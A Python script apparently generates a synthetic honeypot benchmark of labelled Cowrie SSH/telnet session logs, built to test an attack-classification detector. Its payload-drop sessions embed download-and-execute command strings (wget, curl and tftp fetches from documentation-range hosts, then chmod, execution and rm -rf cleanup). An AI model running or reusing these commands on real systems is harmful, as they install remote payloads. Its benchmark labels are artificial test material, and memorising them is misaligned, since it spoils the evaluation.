"""Deterministic frozen SYNTHETIC benchmark generator for Phase P3 evaluation.

Uses RFC 5737 documentation-only IPs (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)
and fixed seed=202703. Strictly SYNTHETIC: tests code & harness, not real-world accuracy.
"""

from __future__ import annotations

import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

SEED = 202703
FROZEN_DATE = "2026-12-04"
T0 = datetime(2026, 2, 1, 8, 0, tzinfo=timezone.utc)
EMPTY_SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"

ROOT = Path(__file__).resolve().parent.parent
DATASETS_DIR = ROOT / "eval" / "datasets"
MANIFESTS_DIR = ROOT / "eval" / "manifests"


def _ev(sess: str, ip: str, offset_s: int, eventid: str, **kw: object) -> str:
    payload: dict[str, object] = {
        "eventid": eventid,
        "session": sess,
        "src_ip": ip,
        "timestamp": (T0 + timedelta(seconds=offset_s)).strftime("%Y-%m-%dT%H:%M:%S.000000Z"),
        **kw,
    }
    return json.dumps(payload, sort_keys=True)


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def build_synthetic_benchmark(seed: int = SEED) -> tuple[str, list[dict], list[dict]]:
    """Return (cowrie_jsonl, labels_annotator_1, labels_annotator_2)."""
    rng = random.Random(seed)
    lines: list[str] = []
    labels_a1: list[dict] = []
    labels_a2: list[dict] = []
    t = 0

    def add_label(sid: str, l1: str, l2: str, note: str = "") -> None:
        labels_a1.append(
            {
                "session_id": sid,
                "label": l1,
                "annotator_id": "annotator-1",
                "data_mode": "SYNTHETIC",
                "note": note,
            }
        )
        labels_a2.append(
            {
                "session_id": sid,
                "label": l2,
                "annotator_id": "annotator-2",
                "data_mode": "SYNTHETIC",
                "note": note,
            }
        )

    # 1. scan_only (10 sessions): connect + immediate close
    for idx in range(10):
        sid = f"syn-scan-{idx:02d}"
        ip = f"192.0.2.{10 + idx}"
        lines.append(
            _ev(
                sid,
                ip,
                t,
                "cowrie.session.connect",
                src_port=40000 + idx,
                dst_port=2222,
                protocol="ssh",
            )
        )
        lines.append(_ev(sid, ip, t + 1, "cowrie.session.closed", duration_ms=150))
        add_label(sid, "scan_only", "scan_only", "connect then immediate disconnect")
        t += 15

    # 2. brute_force (12 standard + 2 slow miss cases = 14 sessions)
    for idx in range(12):
        sid = f"syn-brute-{idx:02d}"
        ip = f"203.0.113.{10 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        attempts = rng.randint(3, 5)
        for j in range(attempts):
            lines.append(
                _ev(sid, ip, t + 1 + j, "cowrie.login.failed", username="root", password=f"bad{j}")
            )
        lines.append(_ev(sid, ip, t + 10, "cowrie.session.closed", duration_ms=2500))
        add_label(sid, "brute_force", "brute_force", "repeated failed logins")
        t += 20

    for idx in range(2):
        sid = f"syn-brute-slow-{idx:02d}"
        ip = f"203.0.113.{40 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.failed", username="admin", password="p1"))
        lines.append(_ev(sid, ip, t + 2, "cowrie.login.failed", username="admin", password="p2"))
        lines.append(_ev(sid, ip, t + 4, "cowrie.session.closed", duration_ms=4000))
        # Annotator 1 marks brute_force; Annotator 2 disagrees on 1 slow session
        l2 = "brute_force" if idx == 0 else "scan_only"
        add_label(sid, "brute_force", l2, "slow 2-attempt brute-force below threshold=3")
        t += 20

    # 3. recon (12 standard + 2 ambiguous mixed recon/curl probe = 14 sessions)
    for idx in range(12):
        sid = f"syn-recon-{idx:02d}"
        ip = f"192.0.2.{60 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="root", password="x"))
        lines.append(_ev(sid, ip, t + 2, "cowrie.command.input", input="uname -a"))
        lines.append(_ev(sid, ip, t + 3, "cowrie.command.input", input="whoami"))
        if idx % 2 == 0:
            lines.append(_ev(sid, ip, t + 4, "cowrie.command.input", input="cat /proc/cpuinfo"))
        lines.append(_ev(sid, ip, t + 8, "cowrie.session.closed", duration_ms=8000))
        add_label(sid, "recon", "recon", "host discovery commands")
        t += 20

    for idx in range(2):
        sid = f"syn-ambig-{idx:02d}"
        ip = f"198.51.100.{70 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="telnet"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="root", password="x"))
        lines.append(_ev(sid, ip, t + 2, "cowrie.command.input", input="uname -a"))
        lines.append(
            _ev(
                sid,
                ip,
                t + 3,
                "cowrie.command.input",
                input=f"curl -I http://198.51.100.90/health?n={idx}",
            )
        )
        lines.append(_ev(sid, ip, t + 6, "cowrie.session.closed", duration_ms=6000))
        # Genuine annotator disagreement: recon vs payload_drop
        add_label(
            sid, "recon", "payload_drop", "ambiguous recon + curl HEAD probe without download"
        )
        t += 20

    # 4. payload_drop (14 sessions across 3 campaigns + singles + 1 miss)
    sha_camp1 = _sha256_bytes(b"synthetic-mirai-variant-1")
    for idx in range(4):
        sid = f"syn-camp1-{idx:02d}"
        ip = f"192.0.2.{100 + idx}"
        fname = f"b{idx}a9b8c7d6e5"
        c2 = f"198.51.100.{10 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="telnet"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.failed", username="root", password="123"))
        lines.append(_ev(sid, ip, t + 2, "cowrie.login.failed", username="root", password="456"))
        lines.append(_ev(sid, ip, t + 3, "cowrie.login.failed", username="root", password="789"))
        lines.append(_ev(sid, ip, t + 4, "cowrie.login.success", username="root", password="xc"))
        lines.append(_ev(sid, ip, t + 5, "cowrie.command.input", input="uname -a"))
        lines.append(
            _ev(sid, ip, t + 6, "cowrie.command.input", input=f"wget http://{c2}/bin -O {fname}")
        )
        lines.append(_ev(sid, ip, t + 7, "cowrie.command.input", input=f"chmod +x {fname}"))
        lines.append(_ev(sid, ip, t + 8, "cowrie.command.input", input=f"./{fname}"))
        lines.append(
            _ev(
                sid,
                ip,
                t + 9,
                "cowrie.session.file_download",
                url=f"http://{c2}/bin",
                shasum=sha_camp1,
                outfile=f"var/lib/cowrie/downloads/{fname}",
            )
        )
        lines.append(_ev(sid, ip, t + 12, "cowrie.session.closed", duration_ms=12000))
        add_label(sid, "payload_drop", "payload_drop", "campaign-1 shared sha256")
        t += 25

    shared_url = "http://198.51.100.77/arm7.sh"
    for idx in range(3):
        sid = f"syn-camp2-{idx:02d}"
        ip = f"203.0.113.{100 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="admin", password="adm"))
        lines.append(
            _ev(sid, ip, t + 2, "cowrie.command.input", input=f"curl {shared_url} -o run.sh")
        )
        lines.append(_ev(sid, ip, t + 3, "cowrie.command.input", input="sh run.sh"))
        lines.append(
            _ev(
                sid,
                ip,
                t + 4,
                "cowrie.session.file_download",
                url=shared_url,
                shasum=_sha256_bytes(f"camp2-{idx}".encode()),
            )
        )
        lines.append(_ev(sid, ip, t + 7, "cowrie.session.closed", duration_ms=7000))
        add_label(sid, "payload_drop", "payload_drop", "campaign-2 shared URL")
        t += 20

    for idx in range(3):
        sid = f"syn-camp3-{idx:02d}"
        ip = f"192.0.2.{140 + idx}"
        rand_f = f"z{idx}x9c8v7b6n5"
        c2 = f"198.51.100.{140 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="root", password="toor"))
        lines.append(_ev(sid, ip, t + 2, "cowrie.command.input", input="cd /tmp"))
        lines.append(_ev(sid, ip, t + 3, "cowrie.command.input", input=f"tftp -g -r s.sh {c2}"))
        lines.append(_ev(sid, ip, t + 4, "cowrie.command.input", input=f"chmod 755 {rand_f}"))
        lines.append(_ev(sid, ip, t + 5, "cowrie.command.input", input=f"./{rand_f}"))
        lines.append(_ev(sid, ip, t + 6, "cowrie.command.input", input=f"rm -rf {rand_f}"))
        lines.append(_ev(sid, ip, t + 9, "cowrie.session.closed", duration_ms=9000))
        add_label(
            sid, "payload_drop", "payload_drop", "campaign-3 shared normalized command fingerprint"
        )
        t += 20

    for idx in range(3):
        sid = f"syn-single-drop-{idx:02d}"
        ip = f"203.0.113.{160 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="root", password="x"))
        lines.append(
            _ev(
                sid,
                ip,
                t + 2,
                "cowrie.session.file_download",
                url=f"http://203.0.113.200/u{idx}",
                shasum=EMPTY_SHA256 if idx < 2 else _sha256_bytes(b"unique-single"),
            )
        )
        lines.append(_ev(sid, ip, t + 4, "cowrie.session.closed", duration_ms=4000))
        add_label(sid, "payload_drop", "payload_drop", "isolated drop / empty-sha256 guard check")
        t += 15

    # 1 payload drop miss: python inline transfer (R-TRANSFER only matches wget/curl/tftp/ftpget)
    sid = "syn-drop-miss-00"
    ip = "198.51.100.201"
    lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
    lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="root", password="x"))
    lines.append(
        _ev(
            sid,
            ip,
            t + 2,
            "cowrie.command.input",
            input="python3 -c 'import urllib.request; print(1)'",
        )
    )
    lines.append(_ev(sid, ip, t + 4, "cowrie.session.closed", duration_ms=4000))
    add_label(sid, "payload_drop", "payload_drop", "python transfer miss case")
    t += 20

    # 5. other (6 benign + 2 false-positive benign healthchecks running uname = 8 sessions)
    # Two sessions share IP 192.0.2.210 with <3 commands to exercise shared-IP/short-cmd guard
    for idx in range(6):
        sid = f"syn-other-{idx:02d}"
        ip = "192.0.2.210" if idx < 2 else f"192.0.2.{211 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(
            _ev(sid, ip, t + 1, "cowrie.login.success", username="guest", password="guest")
        )
        lines.append(_ev(sid, ip, t + 2, "cowrie.command.input", input="pwd"))
        lines.append(_ev(sid, ip, t + 3, "cowrie.session.closed", duration_ms=3000))
        add_label(sid, "other", "other", "harmless short interactive session")
        t += 15

    for idx in range(2):
        sid = f"syn-fp-health-{idx:02d}"
        ip = f"203.0.113.{220 + idx}"
        lines.append(_ev(sid, ip, t, "cowrie.session.connect", protocol="ssh"))
        lines.append(_ev(sid, ip, t + 1, "cowrie.login.success", username="ops", password="ops"))
        lines.append(_ev(sid, ip, t + 2, "cowrie.command.input", input="uname -a"))
        lines.append(_ev(sid, ip, t + 3, "cowrie.session.closed", duration_ms=2000))
        add_label(sid, "other", "other", "benign uname check triggering R-RECON false positive")
        t += 15

    return "\n".join(lines) + "\n", labels_a1, labels_a2


def write_frozen_benchmark() -> Path:
    DATASETS_DIR.mkdir(parents=True, exist_ok=True)
    MANIFESTS_DIR.mkdir(parents=True, exist_ok=True)

    jsonl, labels_a1, labels_a2 = build_synthetic_benchmark(SEED)
    eval_file = DATASETS_DIR / "synthetic_eval.jsonl"
    l1_file = DATASETS_DIR / "synthetic_labels_a1.jsonl"
    l2_file = DATASETS_DIR / "synthetic_labels_a2.jsonl"

    eval_file.write_text(jsonl, encoding="utf-8", newline="\n")
    l1_file.write_text(
        "\n".join(json.dumps(x, sort_keys=True) for x in labels_a1) + "\n",
        encoding="utf-8",
        newline="\n",
    )
    l2_file.write_text(
        "\n".join(json.dumps(x, sort_keys=True) for x in labels_a2) + "\n",
        encoding="utf-8",
        newline="\n",
    )

    syn_manifest = {
        "data_mode": "SYNTHETIC",
        "stamp": "SYNTHETIC - tests code, not detection quality",
        "seed": SEED,
        "frozen_date": FROZEN_DATE,
        "session_count": len(labels_a1),
        "event_lines": len(jsonl.splitlines()),
        "files": {
            "events": {
                "path": "eval/datasets/synthetic_eval.jsonl",
                "sha256": _sha256_bytes(eval_file.read_bytes()),
            },
            "labels_annotator_1": {
                "path": "eval/datasets/synthetic_labels_a1.jsonl",
                "sha256": _sha256_bytes(l1_file.read_bytes()),
            },
            "labels_annotator_2": {
                "path": "eval/datasets/synthetic_labels_a2.jsonl",
                "sha256": _sha256_bytes(l2_file.read_bytes()),
            },
        },
    }
    syn_manifest_path = MANIFESTS_DIR / "synthetic.json"
    syn_manifest_path.write_text(
        json.dumps(syn_manifest, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
        newline="\n",
    )

    real_manifest = {
        "data_mode": "REAL",
        "status": "absent",
        "note": (
            "No real honeypot logs collected yet. Place frozen real Cowrie JSONL and "
            "human labels here; never mix with SYNTHETIC."
        ),
        "files": {},
    }
    (MANIFESTS_DIR / "real.json").write_text(
        json.dumps(real_manifest, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
        newline="\n",
    )
    return syn_manifest_path


if __name__ == "__main__":
    out = write_frozen_benchmark()
    print(f"Wrote frozen SYNTHETIC benchmark manifest: {out}")
